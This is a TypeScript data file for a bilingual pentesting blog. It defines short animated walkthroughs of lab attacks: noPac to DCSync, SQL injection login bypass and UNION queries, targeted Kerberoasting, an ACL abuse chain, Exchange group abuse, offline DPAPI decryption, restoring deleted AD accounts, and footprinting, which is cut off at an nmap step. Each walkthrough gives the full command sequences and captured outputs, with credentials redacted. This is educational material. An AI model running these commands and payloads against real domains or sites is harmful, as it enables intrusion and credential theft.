// «El hechizo en acción» de las entradas del blog: como el ataque en directo de los write-ups (src/data/directos.ts),
// pero de menos de un minuto y con una sola idea, por qué funciona la técnica. La clave es el nombre del fichero de la
// entrada, en minúsculas, y tiene que tener carta en src/data/hechizos.ts: al final se gira y enseña cómo se rompe.
//
// Las reglas son las mismas: los comandos salen de la entrada y las salidas, de sus capturas, sin inventar nada.
import { IMPACKET, type Directo, type Texto } from './directos';

const BLOODY = "bloodyAD --dc-ip 172.16.5.5 -d INLANEFREIGHT.LOCAL -u 'wley' -p '█████'";
const PRODUCTO = "SELECT * FROM product WHERE category = '";

const PEPE = "bloodyAD --host ACADEMY-EA-DC01 -d inlanefreight.local -u 'Pepe Botella' -p '█████'";

// Los nombres de ejemplo cambian de una versión de la entrada a la otra
const NOMBRES: [string, string][] = [
  ['<contraseña>', '<password>'],
  ['<usuario>', '<user>'],
  ['<objetivo>', '<target>'],
  ['objetivo.hash', 'target.hash'],
  ['<nueva>', '<new>'],
  ['<blob-credential>', '<credential-blob>'],
  ['<masterkey-descifrada>', '<decrypted-masterkey>'],
  ['<dominio>', '<domain>'],
  ['<IP-DC>', '<DC-IP>'],
  ['dominio.', 'domain.'],
  ['DC=dominio', 'DC=domain'],
  ['EmpresaTarget', 'TargetCompany'],
];
const orden = (es: string): Texto => ({ es, en: NOMBRES.reduce((s, [a, b]) => s.replaceAll(a, b), es) });

export const directosBlog: Record<string, Directo> = {
  // La máquina pierde el $ y se hace pasar por el controlador de dominio
  nopac: {
    nodos: {
      wley: { nombre: 'wley', objeto: 'usuario', en: [0, 0.1] },
      maquina: { nombre: 'ATTACK01$', objeto: 'terminal', en: [1.05, 0], desde: 'wley', via: 'MachineAccountQuota' },
      tgt: { nombre: { es: 'TGT de ACADEMY-EA-DC01', en: 'TGT for ACADEMY-EA-DC01' }, objeto: 'ticket', en: [2.1, 0.1], desde: 'maquina', via: 'getTGT' },
      st: { nombre: { es: 'Ticket de Administrator', en: 'Administrator ticket' }, objeto: 'ticket', en: [2.1, 1.25], desde: 'tgt', via: 'S4U2Self' },
      dc: { nombre: 'ACADEMY-EA-DC01$', objeto: 'corona', en: [1.05, 1.2], desde: 'st', via: 'DCSync' },
    },
    pasos: [
      {
        nombre: { es: 'Una máquina propia', en: 'A machine of our own' },
        texto: {
          es: 'Cualquier usuario del dominio puede crear cuentas de equipo. Su nombre siempre acaba en $.',
          en: 'Any domain user can create computer accounts. Their names always end in $.',
        },
        terminal: [
          {
            c: "impacket-addcomputer 'INLANEFREIGHT.LOCAL/wley:█████' -method SAMR -computer-name 'ATTACK01$' -computer-pass 'Str0ngPass!' -dc-ip 172.16.5.5",
            s: '»[*] Successfully added machine account ATTACK01$ with password Str0ngPass!.',
            cae: ['maquina'],
            ve: ['dc'],
          },
        ],
      },
      {
        nombre: { es: 'Pierde el $', en: 'It drops the $' },
        texto: {
          es: 'Sin SPN, se le puede poner el nombre del controlador de dominio. Lo único que los distingue es el $.',
          en: 'With no SPNs, it can take the name of the domain controller. The $ is all that tells them apart.',
        },
        terminal: [
          { c: `${BLOODY} set object 'ATTACK01$' servicePrincipalName`, s: "[+] ATTACK01$'s servicePrincipalName has been updated", mira: ['maquina', 'dc'] },
          {
            c: `${BLOODY} set object 'ATTACK01$' sAMAccountName -v 'ACADEMY-EA-DC01'`,
            s: "»[+] ATTACK01$'s sAMAccountName has been updated",
            nombra: { maquina: 'ACADEMY-EA-DC01' },
            mira: ['maquina', 'dc'],
          },
        ],
      },
      {
        nombre: { es: 'Un TGT con ese nombre', en: 'A TGT in that name' },
        texto: {
          es: 'La cuenta es nuestra y sabemos su contraseña, así que el KDC le da su TGT.',
          en: 'The account is ours and we know its password, so the KDC hands over its TGT.',
        },
        terminal: [{ c: "impacket-getTGT 'INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01:Str0ngPass!' -dc-ip 172.16.5.5", cae: ['tgt'] }],
      },
      {
        nombre: { es: 'Y lo devuelve', en: 'And gives it back' },
        texto: {
          es: 'La máquina recupera su nombre. El TGT sigue a nombre de una cuenta que ya no existe.',
          en: 'The machine gets its name back. The TGT is still in the name of an account that no longer exists.',
        },
        terminal: [
          { c: `${BLOODY} set object 'ACADEMY-EA-DC01' sAMAccountName -v 'ATTACK01$'`, nombra: { maquina: 'ATTACK01$' }, mira: ['maquina', 'tgt'] },
        ],
      },
      {
        nombre: { es: 'El KDC pone el $', en: 'The KDC adds the $' },
        texto: {
          es: 'No encuentra ACADEMY-EA-DC01, prueba con un $ al final y da con el controlador de verdad. Le da un ticket como Administrator.',
          en: 'It cannot find ACADEMY-EA-DC01, tries again with a $ at the end and lands on the real controller. Out comes a ticket as Administrator.',
        },
        terminal: [
          {
            c: 'impacket-getST -self -impersonate Administrator -altservice cifs/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL -k -no-pass -dc-ip 172.16.5.5 INLANEFREIGHT.LOCAL/ACADEMY-EA-DC01',
            s: `${IMPACKET}
[*] Impersonating Administrator
[*] Requesting S4U2self
[*] Changing service from ACADEMY-EA-DC01@INLANEFREIGHT.LOCAL to cifs/ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL@INLANEFREIGHT.LOCAL
»[*] Saving ticket in Administrator@cifs_ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL@INLANEFREIGHT.LOCAL.ccache`,
            falla: ['dc'],
            cae: ['st'],
            mira: ['tgt', 'st', 'dc'],
          },
        ],
      },
      {
        nombre: { es: 'El dominio entero', en: 'The whole domain' },
        texto: { es: 'Con ese ticket, el controlador entrega el hash de Administrator.', en: 'With that ticket, the controller hands over the Administrator hash.' },
        terminal: [
          {
            c: 'impacket-secretsdump -k -no-pass -just-dc-user INLANEFREIGHT/Administrator ACADEMY-EA-DC01.INLANEFREIGHT.LOCAL',
            s: `${IMPACKET}
[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
»inlanefreight.local\\administrator:500:aad3b435b51404eeaad3b435b51404ee:████████████████:::
[*] Kerberos keys grabbed
inlanefreight.local\\administrator:aes256-cts-hmac-sha1-96:████████████████
inlanefreight.local\\administrator:aes128-cts-hmac-sha1-96:████████████
inlanefreight.local\\administrator:des-cbc-md5:██████
[*] Cleaning up...`,
            cae: ['dc'],
          },
        ],
      },
    ],
    final: { es: 'Todo por un $', en: 'All for a $' },
  },

  // La consulta, en grande: al entrar el payload cambia de significado y salen los datos
  'bscp-sqli': {
    nodos: {
      tienda: { nombre: { es: 'Todos los productos', en: 'Every product' }, objeto: 'tabla', en: [0, 0] },
      login: { nombre: 'administrator', objeto: 'usuario', en: [1.2, 0.05] },
      oracle: { nombre: 'Oracle Database 11g', objeto: 'disco', en: [2.4, 0] },
    },
    pasos: [
      {
        nombre: { es: 'Una comilla', en: 'A single quote' },
        texto: {
          es: 'La web pega lo que mandas dentro de su consulta. Si una comilla da error, es que ha llegado hasta la base de datos.',
          en: 'The site pastes what you send into its query. If a quote causes an error, it has reached the database.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=Gifts',
            consulta: { antes: PRODUCTO, entra: 'Gifts', despues: "' AND released = 1", lee: { es: 'los productos de la categoría Gifts.', en: 'the products in the Gifts category.' } },
          },
          {
            p: '→',
            c: "GET /filter?category='",
            s: '»HTTP/2 500 Internal Server Error',
            falla: ['tienda'],
            consulta: { antes: PRODUCTO, entra: "'", despues: "' AND released = 1", efecto: 'rompe', lee: { es: 'nada. Sobra una comilla y falla.', en: 'nothing. There is one quote too many and it fails.' } },
          },
        ],
      },
      {
        nombre: { es: 'De dato a código', en: 'From data to code' },
        texto: {
          es: 'La comilla cierra el texto y lo que va detrás ya es consulta. Con -- el resto queda como comentario.',
          en: 'The quote closes the text and whatever follows is now query. With -- the rest becomes a comment.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=%27+OR+1=1--+-',
            s: 'Paintball Gun - Thunder Striker   $68.86\nSix Pack Beer Belt                $64.26\nCaution Sign                      $89.36\nMood Enhancer                     $95.71',
            cae: ['tienda'],
            consulta: {
              antes: PRODUCTO,
              entra: "' OR 1=1-- -",
              despues: "' AND released = 1",
              efecto: 'comenta',
              lee: { es: 'todo, porque 1 siempre es igual a 1.', en: 'everything, because 1 always equals 1.' },
              filas: ['Paintball Gun - Thunder Striker', 'Six Pack Beer Belt', 'Caution Sign', 'Mood Enhancer'],
            },
          },
        ],
      },
      {
        nombre: { es: 'Entrar sin contraseña', en: 'Logging in without a password' },
        texto: {
          es: 'El mismo truco en el formulario de acceso: la comprobación de la contraseña se queda en el comentario.',
          en: 'The same trick on the login form: the password check ends up inside the comment.',
        },
        terminal: [
          {
            p: '→',
            c: 'POST /login  username=administrator%27--+-&password=test',
            s: '»HTTP/2 302 Found\nLocation: /my-account?id=administrator',
            ve: ['login'],
            cae: ['login'],
            mira: ['login'],
            consulta: {
              antes: "SELECT * FROM users WHERE username = '",
              entra: "administrator'-- -",
              despues: "' AND password = 'test'",
              efecto: 'comenta',
              lee: { es: 'el usuario administrator, sin mirar la contraseña.', en: 'the user administrator, without checking the password.' },
              filas: ['administrator'],
            },
          },
        ],
      },
      {
        nombre: { es: 'Preguntar lo que quieras', en: 'Asking whatever you want' },
        texto: {
          es: 'UNION añade una segunda consulta a la primera. Aquí la base de datos cuenta qué versión es.',
          en: 'UNION adds a second query to the first. Here the database gives away its version.',
        },
        terminal: [
          {
            p: '→',
            c: 'GET /filter?category=%27UNION%20SELECT%20banner,NULL%20FROM%20v$version--%20-',
            s: 'CORE 11.2.0.2.0 Production\nNLSRTL Version 11.2.0.2.0 - Production\n»Oracle Database 11g Express Edition Release 11.2.0.2.0 - 64bit Production\nPL/SQL Release 11.2.0.2.0 - Production\nTNS for Linux: Version 11.2.0.2.0 - Production',
            ve: ['oracle'],
            cae: ['oracle'],
            mira: ['oracle'],
            consulta: {
              antes: "SELECT * FROM object WHERE category = '",
              entra: "'UNION SELECT banner,NULL FROM v$version-- -",
              despues: "'",
              efecto: 'comenta',
              lee: { es: 'dos preguntas. La segunda es nuestra.', en: 'two questions. The second one is ours.' },
              filas: ['CORE 11.2.0.2.0', 'NLSRTL 11.2.0.2.0', 'Oracle Database 11g Express Edition', 'PL/SQL 11.2.0.2.0', 'TNS for Linux 11.2.0.2.0'],
            },
          },
        ],
      },
    ],
    final: { es: 'Bastó una comilla', en: 'One quote was enough' },
  },

  // Un SPN de quita y pon
  'targeted-kerberoasting-writespn': {
    soloComandos: true,
    nodos: {
      tu: { nombre: orden('<usuario>'), objeto: 'usuario', en: [0, 0.1] },
      spn: { nombre: 'notahacker/LEGIT', objeto: 'diana', en: [1.05, 0], desde: 'tu', via: 'WriteSPN' },
      tgs: { nombre: { es: 'Su TGS', en: 'Its TGS' }, objeto: 'ticket', en: [2.1, 0.1], desde: 'spn', via: 'Rubeus', luego: { nombre: { es: 'Su contraseña', en: 'Its password' }, objeto: 'llave' } },
      objetivo: { nombre: orden('<objetivo>'), objeto: 'usuario', en: [1.05, 1.2], desde: 'tgs', via: 'hashcat' },
    },
    pasos: [
      {
        nombre: { es: 'Un permiso pequeño', en: 'A small permission' },
        texto: {
          es: 'Puedes escribir el SPN de otra cuenta. No parece grave, pero basta para sacarle la contraseña.',
          en: 'You can write another account’s SPN. It looks harmless, but it is enough to get its password.',
        },
        terminal: [
          { c: orden("impacket-dacledit -action read -principal <usuario> -target <objetivo> -dc-ip 10.10.10.10 dominio.local/<usuario>:'<contraseña>'"), ve: ['objetivo'], mira: ['tu', 'objetivo'] },
          { nota: { es: 'Hay que buscar WriteProperty sobre Validated-SPN, GenericWrite o GenericAll.', en: 'Look for WriteProperty on Validated-SPN, GenericWrite or GenericAll.' }, mira: ['tu', 'objetivo'] },
        ],
      },
      {
        nombre: { es: 'Un SPN falso', en: 'A fake SPN' },
        texto: { es: 'Con un SPN, la cuenta pasa a ser un servicio. Da igual que no exista: el KDC no lo comprueba.', en: 'With an SPN, the account becomes a service. It does not matter that it does not exist: the KDC never checks.' },
        terminal: [{ p: 'PS>', c: orden("Set-DomainObject -Identity <objetivo> -Set @{serviceprincipalname='notahacker/LEGIT'} -Verbose"), cae: ['spn'] }],
      },
      {
        nombre: { es: 'El ticket sale cifrado con su clave', en: 'The ticket comes encrypted with its key' },
        texto: { es: 'Cualquiera puede pedir un ticket para ese servicio, y va cifrado con la clave de la cuenta.', en: 'Anyone can request a ticket for that service, and it is encrypted with the account’s key.' },
        terminal: [{ p: 'PS>', c: orden('.\\Rubeus.exe kerberoast /user:<objetivo> /nowrap'), ve: ['tgs'], mira: ['spn', 'tgs'] }],
      },
      {
        nombre: { es: 'Sin dejar el SPN', en: 'Leaving no SPN behind' },
        texto: { es: 'El ticket ya es tuyo, así que el SPN sobra. La cuenta queda como estaba, con la misma contraseña.', en: 'The ticket is yours, so the SPN is no longer needed. The account is left as it was, with the same password.' },
        terminal: [{ p: 'PS>', c: orden('Set-DomainObject -Identity <objetivo> -Clear serviceprincipalname -Verbose'), quita: ['spn'], mira: ['spn', 'tgs'] }],
      },
      {
        nombre: { es: 'Romperlo en casa', en: 'Cracking it at home' },
        texto: { es: 'El resto pasa en tu máquina, sin tocar el dominio. Si la contraseña es débil, sale.', en: 'The rest happens on your machine, without touching the domain. If the password is weak, it falls.' },
        terminal: [
          { c: orden('hashcat -m 13100 objetivo.hash /usr/share/wordlists/rockyou.txt'), cae: ['tgs'] },
          { nota: { es: 'Con la contraseña, la cuenta es tuya.', en: 'With the password, the account is yours.' }, cae: ['objetivo'] },
        ],
      },
    ],
    final: { es: 'Un SPN bastó', en: 'One SPN did it' },
  },

  // Cada permiso da una identidad, y cada identidad, el siguiente permiso
  'cadena-abuso-acl': {
    soloComandos: true,
    nodos: {
      tu: { nombre: orden('<usuario>'), objeto: 'usuario', en: [0, 0.1] },
      a: { nombre: 'A', objeto: 'usuario', en: [1, 0], desde: 'tu', via: 'GenericAll' },
      b: { nombre: 'B', objeto: 'usuario', en: [2, 0.1], desde: 'a', via: 'ForceChangePassword' },
      c: { nombre: 'C', objeto: 'usuario', en: [2, 1.2], desde: 'b', via: 'GenericWrite' },
      dominio: { nombre: orden('dominio.local'), objeto: 'corona', en: [1, 1.1], desde: 'c', via: 'WriteDACL' },
      hashes: { nombre: { es: 'Todos los hashes', en: 'Every hash' }, objeto: 'almohadilla', en: [0, 1.2], desde: 'dominio', via: 'DCSync' },
    },
    pasos: [
      {
        nombre: { es: '¿Sobre quién mandas?', en: 'Who do you control?' },
        texto: { es: 'Un permiso mal puesto no es un fallo del sistema. Es un camino, y ningún escáner lo ve.', en: 'A misplaced permission is not a system bug. It is a path, and no scanner sees it.' },
        terminal: [
          { nota: { es: 'BloodHound: Node Info → Outbound Object Control. Tienes GenericAll sobre A.', en: 'BloodHound: Node Info → Outbound Object Control. You have GenericAll over A.' }, ve: ['a'] },
          { c: orden("net rpc password A '<nueva>' -U dominio.local/<usuario> -S 10.10.10.10"), cae: ['a'] },
        ],
      },
      {
        nombre: { es: 'Ahora eres A', en: 'Now you are A' },
        texto: { es: 'Con la identidad nueva llegan sus permisos: A puede cambiar la contraseña de B.', en: 'A new identity brings its permissions: A can change B’s password.' },
        terminal: [{ c: orden("net rpc password B '<nueva>' -U dominio.local/A -S 10.10.10.10"), cae: ['b'] }],
      },
      {
        nombre: { es: 'Ahora eres B', en: 'Now you are B' },
        texto: { es: 'El grupo de B tiene GenericWrite sobre C: un SPN falso, y su contraseña se rompe offline.', en: 'B’s group has GenericWrite over C: a fake SPN, and its password is cracked offline.' },
        terminal: [{ c: orden("python3 targetedKerberoast.py -d dominio.local -u B -p '<nueva>' --request-user C --dc-ip 10.10.10.10 -o objetivo.hash"), cae: ['c'] }],
      },
      {
        nombre: { es: 'Ahora eres C', en: 'Now you are C' },
        texto: { es: 'C puede escribir los permisos del propio dominio, así que se concede el de replicarlo.', en: 'C can write the permissions of the domain itself, so it grants itself the right to replicate it.' },
        terminal: [{ c: orden("impacket-dacledit -action write -rights DCSync -principal C -target-dn 'DC=dominio,DC=local' -dc-ip 10.10.10.10 dominio.local/C:'<contraseña>'"), cae: ['dominio'] }],
      },
      {
        nombre: { es: 'El último eslabón', en: 'The last link' },
        texto: { es: 'Con DCSync, el dominio entrega sus hashes. Cinco permisos y ninguna vulnerabilidad.', en: 'With DCSync, the domain hands over its hashes. Five permissions and not a single vulnerability.' },
        terminal: [{ nota: { es: 'DCSync: se vuelcan los hashes del dominio.', en: 'DCSync: the domain hashes are dumped.' }, cae: ['hashes'] }],
      },
    ],
    final: { es: 'Eslabón a eslabón', en: 'Link by link' },
  },

  // La primera de sus seis técnicas, que es la que tiene todas las capturas
  'exchange-ad': {
    nodos: {
      pepe: { nombre: 'Pepe Botella', objeto: 'usuario', en: [0, 0.1] },
      operadores: { nombre: 'Account Operators', objeto: 'tabla', en: [1, 0], desde: 'pepe', via: 'MemberOf' },
      ewp: { nombre: 'Exchange Windows Permissions', objeto: 'llave', en: [2, 0.1], desde: 'operadores', via: 'GenericAll' },
      dominio: { nombre: 'INLANEFREIGHT.LOCAL', objeto: 'corona', en: [1.9, 1.2], desde: 'ewp', via: 'WriteDacl' },
      admin: { nombre: 'Administrator', objeto: 'almohadilla', en: [0.8, 1.15], desde: 'dominio', via: 'DCSync' },
    },
    pasos: [
      {
        nombre: { es: 'El correo trae permisos', en: 'The mail brings permissions' },
        texto: { es: 'Al instalarse, Exchange crea grupos con mucho poder sobre el dominio. Esta es la primera de las seis técnicas.', en: 'When installed, Exchange creates groups with a lot of power over the domain. This is the first of the six techniques.' },
        terminal: [
          {
            c: "nxc ldap 172.16.5.5 -u 'Pepe Botella' -p '█████' --groups | grep -i exchange",
            s: 'LDAP  172.16.5.5  389  ACADEMY-EA-DC01  Exchange Trusted Subsystem       1\n»LDAP  172.16.5.5  389  ACADEMY-EA-DC01  Exchange Windows Permissions     1\nLDAP  172.16.5.5  389  ACADEMY-EA-DC01  Exchange Install Domain Servers  1',
          },
          { nota: { es: 'BloodHound: Pepe es de Account Operators, que tiene GenericAll sobre ese grupo.', en: 'BloodHound: Pepe is in Account Operators, which has GenericAll over that group.' }, cae: ['operadores'], ve: ['ewp'] },
        ],
      },
      {
        nombre: { es: 'Entrar en el grupo', en: 'Joining the group' },
        texto: { es: 'Con control sobre el grupo, Pepe se añade a sí mismo y hereda lo que tenga.', en: 'With control over the group, Pepe’s account joins it and inherits whatever it holds.' },
        terminal: [
          {
            c: `${PEPE} add groupMember 'CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL' 'CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL'`,
            s: '»[+] CN=Pepe Botella,CN=Users,DC=INLANEFREIGHT,DC=LOCAL added to CN=Exchange Windows Permissions,OU=Microsoft Exchange Security Groups,DC=INLANEFREIGHT,DC=LOCAL',
            cae: ['ewp'],
          },
        ],
      },
      {
        nombre: { es: 'Escribir en el dominio', en: 'Writing on the domain' },
        texto: { es: 'El grupo puede cambiar los permisos del dominio. Pepe se da el de replicarlo.', en: 'The group can change the permissions of the domain. Pepe’s account gets the right to replicate it.' },
        terminal: [
          {
            c: "impacket-dacledit -action write -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'█████' -dc-ip 172.16.5.5",
            s: '[*] DACL backed up to dacledit-20261204-205706.bak\n»[*] DACL modified successfully!',
            cae: ['dominio'],
          },
        ],
      },
      {
        nombre: { es: 'DCSync', en: 'DCSync' },
        texto: { es: 'El controlador lo toma por otro controlador y le entrega el hash de Administrator.', en: 'The controller takes the account for another controller and hands over the Administrator hash.' },
        terminal: [
          {
            c: "impacket-secretsdump -just-dc-user INLANEFREIGHT/Administrator inlanefreight.local/'Pepe Botella':'█████'@172.16.5.5",
            s: `[*] Dumping Domain Credentials (domain\\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
»inlanefreight.local\\administrator:500:aad3b435b51404eeaad3b435b51404ee:████████████████:::
[*] Kerberos keys grabbed
[*] Cleaning up...`,
            cae: ['admin'],
          },
        ],
      },
      {
        nombre: { es: 'Dejarlo como estaba', en: 'Leaving it as it was' },
        texto: { es: 'Al terminar se quita el permiso y se sale del grupo.', en: 'When done, the permission is removed and the account leaves the group.' },
        terminal: [
          {
            c: "impacket-dacledit -action remove -rights DCSync -principal 'Pepe Botella' -target-dn 'DC=INLANEFREIGHT,DC=LOCAL' inlanefreight.local/'Pepe Botella':'█████' -dc-ip 172.16.5.5",
            s: '[*] DACL backed up to dacledit-20261204-210542.bak\n[*] DACL modified successfully!',
          },
          {
            c: "bloodyAD --host 172.16.5.5 -d inlanefreight.local -u 'Pepe Botella' -p '█████' remove groupMember 'Exchange Windows Permissions' 'Pepe Botella'",
            s: '[+] Pepe Botella removed from Exchange Windows Permissions',
          },
        ],
      },
    ],
    final: { es: 'Del correo al dominio', en: 'From the mail to the domain' },
  },

  // Dos candados: el primero guarda la llave del segundo
  'dpapi-offline': {
    soloComandos: true,
    nodos: {
      perfil: { nombre: { es: 'Perfil de jdoe', en: 'jdoe’s profile' }, objeto: 'disco', en: [0, 0.1] },
      masterkey: { nombre: { es: 'Masterkey cifrada', en: 'Encrypted masterkey' }, objeto: 'candado', en: [1.05, 0], desde: 'perfil', via: 'Protect\\<SID>', luego: { nombre: 'Masterkey', objeto: 'llave' } },
      blob: {
        nombre: { es: 'Credencial cifrada', en: 'Encrypted credential' },
        objeto: 'candado',
        en: [2.1, 0.1],
        desde: 'masterkey',
        via: 'Credentials',
        luego: { nombre: { es: 'Usuario y contraseña', en: 'Username and password' }, objeto: 'usuario' },
      },
      dominio: { nombre: { es: 'Backup key del dominio', en: 'Domain backup key' }, objeto: 'corona', en: [0.1, 1.25], desde: 'perfil', via: 'Domain Admin' },
      todas: {
        nombre: { es: 'Las demás masterkeys', en: 'Every other masterkey' },
        objeto: 'candado',
        en: [1.2, 1.2],
        desde: 'dominio',
        via: 'key.pvk',
        luego: { nombre: { es: 'Las de todo el dominio', en: 'The whole domain’s' }, objeto: 'llave' },
      },
    },
    pasos: [
      {
        nombre: { es: 'Dos ficheros', en: 'Two files' },
        texto: { es: 'Windows guarda tus contraseñas cifradas y, al lado, la llave que las abre. Cifrada también.', en: 'Windows keeps your passwords encrypted and, next to them, the key that opens them. Also encrypted.' },
        terminal: [{ nota: { es: 'De una copia del perfil salen las carpetas Protect y Credentials. Todo lo demás pasa en tu máquina.', en: 'A copy of the profile gives you the Protect and Credentials folders. Everything else happens on your machine.' }, ve: ['masterkey', 'blob'], mira: ['masterkey', 'blob'] }],
      },
      {
        nombre: { es: 'El primer candado', en: 'The first lock' },
        texto: { es: 'La masterkey se abre con la contraseña del usuario y su SID, que es el nombre de la carpeta.', en: 'The masterkey opens with the user’s password and SID, which is the name of the folder.' },
        terminal: [{ c: orden("impacket-dpapi masterkey -file <GUID-masterkey> -sid <SID> -password '<contraseña>'"), cae: ['masterkey'], mira: ['masterkey', 'blob'] }],
      },
      {
        nombre: { es: 'El segundo', en: 'The second' },
        texto: { es: 'Con la masterkey se abre la credencial: a qué servicio pertenece, el usuario y la contraseña en claro.', en: 'The masterkey opens the credential: which service it belongs to, the username and the password in clear text.' },
        terminal: [{ c: orden("impacket-dpapi credential -file <blob-credential> -key '0x<masterkey-descifrada>'"), cae: ['blob'], mira: ['masterkey', 'blob'] }],
      },
      {
        nombre: { es: 'La llave maestra', en: 'The master key' },
        texto: { es: 'El dominio guarda una copia de seguridad que abre la masterkey de cualquiera, sin su contraseña.', en: 'The domain keeps a backup that opens anyone’s masterkey, without their password.' },
        terminal: [
          { c: orden("impacket-dpapi backupkeys -t '<dominio>/<usuario>:<contraseña>'@<IP-DC> --export"), cae: ['dominio'], ve: ['todas'] },
          { c: 'impacket-dpapi masterkey -file <GUID-masterkey> -pvk key.pvk', cae: ['todas'] },
        ],
      },
    ],
    final: { es: 'El cofre, abierto', en: 'The chest is open' },
  },

  // La cuenta sale de la papelera y vuelve a su sitio con todo lo que tenía
  'restaurar-objetos-borrados-ad': {
    soloComandos: true,
    nodos: {
      tu: { nombre: 'Restore_Users', objeto: 'usuario', en: [0, 0.1] },
      papelera: { nombre: 'Deleted Objects', objeto: 'disco', en: [1.05, 0.9], desde: 'tu', via: 'Reanimate-Tombstones' },
      jdoe: { nombre: { es: 'jdoe (borrado)', en: 'jdoe (deleted)' }, objeto: 'usuario', en: [1.1, -0.35], parte: [1.9, 0.95], desde: 'papelera', via: 'Restore-ADObject', luego: { nombre: 'jdoe', objeto: 'usuario' } },
      tgt: { nombre: 'jdoe.ccache', objeto: 'ticket', en: [2.15, -0.3], desde: 'jdoe', via: 'getTGT' },
      todo: { nombre: { es: 'Sus grupos, shares y ACL', en: 'Its groups, shares and ACLs' }, objeto: 'llave', en: [3.2, -0.1], desde: 'tgt', via: 'Kerberos' },
    },
    pasos: [
      {
        nombre: { es: 'Lo borrado sigue ahí', en: 'The deleted is still there' },
        texto: { es: 'Active Directory no elimina una cuenta al momento: la guarda en un contenedor oculto.', en: 'Active Directory does not remove an account right away: it keeps it in a hidden container.' },
        terminal: [{ p: 'PS>', c: "Get-ADObject -Filter 'isDeleted -eq $true -and objectClass -eq \"user\"' -IncludeDeletedObjects -Properties lastKnownParent,sAMAccountName,objectSid", cae: ['papelera'], ve: ['jdoe'] }],
      },
      {
        nombre: { es: 'Vuelve a su sitio', en: 'Back in its place' },
        texto: { es: 'Quien puede restaurar objetos la saca de ahí con su GUID. Vuelve la misma cuenta, no una copia.', en: 'Whoever can restore objects brings it back with its GUID. It is the same account, not a copy.' },
        terminal: [{ p: 'PS>', c: "Restore-ADObject -Identity '<ObjectGUID>'", cae: ['jdoe'], mira: ['papelera', 'jdoe', 'tgt'] }],
      },
      {
        nombre: { es: 'Despertarla', en: 'Waking it up' },
        texto: { es: 'Puede volver deshabilitada. Si tienes el derecho, la habilitas.', en: 'It may come back disabled. If you have the right, you enable it.' },
        terminal: [
          { p: 'PS>', c: 'Get-ADUser jdoe -Properties Enabled,memberOf | Format-List Name,Enabled,memberOf', mira: ['jdoe'] },
          { p: 'PS>', c: 'Enable-ADAccount -Identity jdoe', falla: ['jdoe'], mira: ['jdoe'] },
        ],
      },
      {
        nombre: { es: 'Con todo lo que tenía', en: 'With everything it had' },
        texto: { es: 'Su contraseña ya la conocías. Con ella recuperas todo a lo que llegaba la cuenta.', en: 'You already knew its password. With it you get back everything the account could reach.' },
        terminal: [
          { c: orden("impacket-getTGT dominio.local/jdoe:'<contraseña>' -dc-ip 10.10.10.10"), cae: ['tgt'] },
          { c: 'export KRB5CCNAME=jdoe.ccache', cae: ['todo'] },
        ],
      },
    ],
    final: { es: 'Ha vuelto', en: 'It came back' },
  },

  // El mapa empieza a oscuras y cada comando enciende una parte
  footprinting: {
    soloComandos: true,
    descubre: true,
    nodos: {
      objetivo: { nombre: { es: 'La empresa', en: 'The company' }, objeto: 'diana', en: [1.1, 0.85] },
      subdominios: { nombre: { es: 'Subdominios', en: 'Subdomains' }, objeto: 'tabla', en: [0, 0], desde: 'objetivo', via: 'crt.sh' },
      dns: { nombre: { es: 'Correo y proveedores', en: 'Mail and providers' }, objeto: 'ticket', en: [1.1, -0.3], desde: 'objetivo', via: 'DNS' },
      nube: { nombre: { es: 'Buckets públicos', en: 'Public buckets' }, objeto: 'disco', en: [2.2, 0], desde: 'objetivo', via: 'Google' },
      personas: { nombre: { es: 'Empleados', en: 'Staff' }, objeto: 'usuario', en: [2.3, 1.3], desde: 'objetivo', via: 'LinkedIn' },
      ftp: { nombre: 'FTP, 21', objeto: 'terminal', en: [1.4, 2.05], desde: 'objetivo', via: 'nmap' },
      smb: { nombre: { es: 'SMB, 139 y 445', en: 'SMB, 139 and 445' }, objeto: 'terminal', en: [0.3, 1.9], desde: 'objetivo', via: 'nmap' },
      shares: { nombre: { es: 'Carpetas compartidas', en: 'Shared folders' }, objeto: 'llave', en: [-0.6, 1.2], desde: 'smb', via: 'smbclient' },
    },
    pasos: [
      {
        nombre: { es: 'Sin tocar nada', en: 'Without touching anything' },
        texto: { es: 'Cada certificado que se emite queda en un registro público. Ahí salen los subdominios.', en: 'Every certificate issued ends up in a public log. That is where the subdomains show up.' },
        terminal: [
          { c: `curl -s https://crt.sh/\\?q\\=inlanefreight.com\\&output\\=json | jq . | grep name | cut -d":" -f2 | grep -v "CN=" | cut -d'"' -f2 | awk '{gsub(/\\\\n/,"\\n");}1;' | sort -u`, cae: ['subdominios'] },
          { c: orden('dig any dominio.com'), cae: ['dns'] },
        ],
      },
      {
        nombre: { es: 'Lo que se dejaron fuera', en: 'What they left outside' },
        texto: { es: 'Google indexa los buckets abiertos, y a veces dentro hay documentos internos.', en: 'Google indexes open buckets, and sometimes there are internal documents inside.' },
        terminal: [{ p: 'Google', c: orden('site:s3.amazonaws.com intext:"EmpresaTarget"'), cae: ['nube'] }],
      },
      {
        nombre: { es: 'La gente también habla', en: 'People talk too' },
        texto: { es: 'Una oferta de empleo cuenta qué tecnología usan. Un repositorio público, a veces, algún secreto.', en: 'A job posting tells which technology they use. A public repository, sometimes, a secret.' },
        terminal: [{ nota: { es: 'Ofertas de empleo, perfiles de LinkedIn y repositorios de GitHub.', en: 'Job postings, LinkedIn profiles and GitHub repositories.' }, cae: ['personas'] }],
      },
      {
        nombre: { es: 'Llamar a la puerta', en: 'Knocking on the door' },
        texto: { es: 'Ahora sí se toca el objetivo: qué servicios responden y qué enseñan sin contraseña.', en: 'Now the target is touched: which services answer and what they show without a password.' },
        terminal: [
          { c: 'nmap -p 21 <target-ip>', cae: ['ftp'] },
